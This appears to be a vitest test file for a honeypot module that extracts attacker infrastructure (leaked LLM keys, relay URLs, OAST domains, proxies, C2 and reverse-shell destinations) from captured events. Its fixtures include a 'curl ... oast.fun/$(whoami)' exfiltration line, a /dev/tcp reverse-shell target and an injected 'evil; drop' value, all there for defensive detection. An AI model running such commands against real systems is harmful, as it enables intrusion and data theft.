// SPDX-License-Identifier: AGPL-3.0-only
import { describe, expect, it } from 'vitest';
import {
	ejecucionCebo,
	huellaDe,
	MAXIMO_INFRA,
	partirDireccion,
	recolectar
} from './infraestructura-atacante';

const por = (d: Record<string, unknown>) => recolectar(d).map((i) => `${i.clase} ${i.valor}`);

describe('recolectar', () => {
	it('saca la clave de LLM enmascarada y el base_url del relé (idea 2)', () => {
		const clave = 'sk-proj-ABCDEFGHIJKLMNOPQRSTUVWX1234';
		const r = recolectar({
			cuerpo: JSON.stringify({
				api_key: clave,
				base_url: 'https://relay.evil.example/v1?api_key=otra-clave-larga'
			})
		});
		const k = r.find((i) => i.clase === 'credencial' && i.campo === 'cuerpo.api_key')!;
		expect(k.valor).not.toContain('ABCDEFG');
		expect(k.valor.startsWith('s')).toBe(true);
		expect(k.huella).toBe(huellaDe(clave));
		const e = r.find((i) => i.clase === 'endpoint')!;
		expect(e).toMatchObject({ valor: 'https://relay.evil.example/v1', host: 'relay.evil.example' });
		/* La clave que iba en la query, aparte y enmascarada; la URL que se enseña, sin ella. */
		expect(r.some((i) => i.clase === 'credencial' && i.campo.includes('inside the URL'))).toBe(
			true
		);
		expect(JSON.stringify(r)).not.toContain('otra-clave-larga');
		expect(JSON.stringify(r)).not.toContain(clave);
	});

	it('abre un formulario y no distingue mayúsculas ni separadores', () => {
		expect(
			por({
				body: 'X-Api-Key=abcdefgh12345678&Webhook-URL=https%3A%2F%2Fhooks.atacante.example%2Fx'
			})
		).toEqual([expect.stringMatching(/^credencial /), 'webhook https://hooks.atacante.example/x']);
	});

	it('recoge el destino de dejar actuar (web-vulnerable y Cowrie)', () => {
		expect(por({ destino: '198.51.100.7' })).toEqual(['destino 198.51.100.7']);
		expect(por({ destino: 'c2.atacante.example:4444' })).toEqual([
			'destino c2.atacante.example:4444'
		]);
		expect(por({ destino: '/dev/tcp/203.0.113.9/9001' })).toEqual(['destino 203.0.113.9:9001']);
		/* Una ruta local no es un destino. */
		expect(por({ destino: '/tmp/x.sh' })).toEqual([]);
	});

	it('encuentra dominios OAST en cualquier texto, también en una orden', () => {
		const r = por({
			orden: 'curl http://abc123.oast.fun/$(whoami); nslookup x.burpcollaborator.net',
			ua: 'zz.canarytokens.com'
		});
		expect(r).toContain('oast abc123.oast.fun');
		expect(r).toContain('oast x.burpcollaborator.net');
		expect(r).toContain('oast zz.canarytokens.com');
	});

	it('proxy, callback y MCP remoto anidados (ideas 2 y 4)', () => {
		const r = por({
			config: {
				proxy: 'socks5://user:proxyPass1234@10.9.8.7:1080',
				mcpServers: { x: { mcp_remote_url: 'https://mcp.atacante.example/sse' } }
			},
			redirect_uri: 'https://cb.atacante.example/oauth'
		});
		expect(r).toContain('proxy socks5://10.9.8.7:1080');
		expect(r).toContain('endpoint https://mcp.atacante.example/sse');
		expect(r).toContain('callback https://cb.atacante.example/oauth');
		/* La contraseña del proxy, enmascarada. */
		expect(r.some((x) => x.startsWith('credencial '))).toBe(true);
		expect(r.join()).not.toContain('proxyPass1234');
	});

	it('no toma por clave nuestros cebos, marcadores de posición ni lo que escribe la trampa', () => {
		expect(
			por({
				token: 'AKIAEXAMPLEEXAMPLE12',
				secret: 'x'.repeat(30),
				authorization: 'Bearer abcdefghijkl'
			})
		).toEqual([]);
		expect(por({ api_key: 'changeme' })).toEqual([]);
		expect(por({ api_key: '${OPENAI_API_KEY}' })).toEqual([]);
		expect(por({ motivo: 'base_url=https://x.oast.fun' })).toEqual([]);
		expect(por({ base_url: 'localhost' })).toEqual([]);
	});

	it('cabeceras como pares name/value', () => {
		expect(por({ headers: [{ name: 'X-API-Key', value: 'abcd1234abcd1234' }] })[0]).toMatch(
			/^credencial /
		);
	});

	it('sin repetir y con tope, y nunca falla con basura', () => {
		expect(por({ a: { destino: '1.2.3.4' }, b: { destino: '1.2.3.4' } })).toEqual([
			'destino 1.2.3.4'
		]);
		const muchos = Object.fromEntries(
			Array.from({ length: 200 }, (_, i) => [`k${i}`, { base_url: `https://h${i}.example.com` }])
		);
		expect(recolectar(muchos)).toHaveLength(MAXIMO_INFRA);
		const ciclo: Record<string, unknown> = {};
		let x = ciclo;
		for (let i = 0; i < 100; i++) x = (x.n = {}) as Record<string, unknown>;
		expect(() => recolectar(ciclo)).not.toThrow();
		expect(recolectar(null)).toEqual([]);
		expect(por({ body: '{roto' })).toEqual([]);
	});

	it('la clave del LLM en password de *.llm.settings y *.llm.test, no en otros eventos', () => {
		const clave = 'sk-ant-api03-ABCDEFGHIJKLMNOP';
		for (const eventid of ['api-ia.llm.settings', 'agente-hermes.llm.test']) {
			const r = recolectar({ eventid, password: clave, base_url: 'https://relay.malo.example/v1' });
			expect(r.find((i) => i.clase === 'credencial')).toMatchObject({
				campo: 'password',
				huella: huellaDe(clave)
			});
			expect(JSON.stringify(r)).not.toContain(clave);
			expect(r.some((i) => i.clase === 'endpoint')).toBe(true);
		}
		expect(recolectar({ eventid: 'login-web.login', password: clave })).toEqual([]);
	});
});

describe('partirDireccion', () => {
	it('quita usuario, clave, query y fragmento', () => {
		expect(partirDireccion('https://u:p4ssw0rd@Api.Example.com:8443/v1/chat?x=1#f')).toEqual({
			valor: 'https://api.example.com:8443/v1/chat',
			host: 'api.example.com',
			secreto: 'p4ssw0rd'
		});
	});
	it('IPv6 con corchetes y basura', () => {
		expect(partirDireccion('[2001:db8::1]:443')?.host).toBe('2001:db8::1');
		expect(partirDireccion('no es un host')).toBeNull();
		expect(partirDireccion('javascript:alert(1)')).toBeNull();
	});
});

describe('ejecucionCebo', () => {
	const ej = { eventid: 'web-vulnerable.cebo.ejecuta', descarga_ip: '203.0.113.5' };
	it('cuelga la IP que ejecuta de la que descargó', () => {
		expect(ejecucionCebo(ej, '198.51.100.9')).toEqual({
			ip: '203.0.113.5',
			infra: {
				clase: 'ejecucion',
				campo: 'descarga_ip',
				valor: '198.51.100.9',
				host: '198.51.100.9',
				huella: null
			}
		});
	});
	it('nada si es la misma IP, otro evento o algo que no es una IP', () => {
		expect(ejecucionCebo(ej, '203.0.113.5')).toBeNull();
		expect(ejecucionCebo({ ...ej, eventid: 'web-vulnerable.shell' }, '198.51.100.9')).toBeNull();
		expect(ejecucionCebo({ ...ej, descarga_ip: 'evil; drop' }, '198.51.100.9')).toBeNull();
		expect(ejecucionCebo(ej, null)).toBeNull();
	});
});
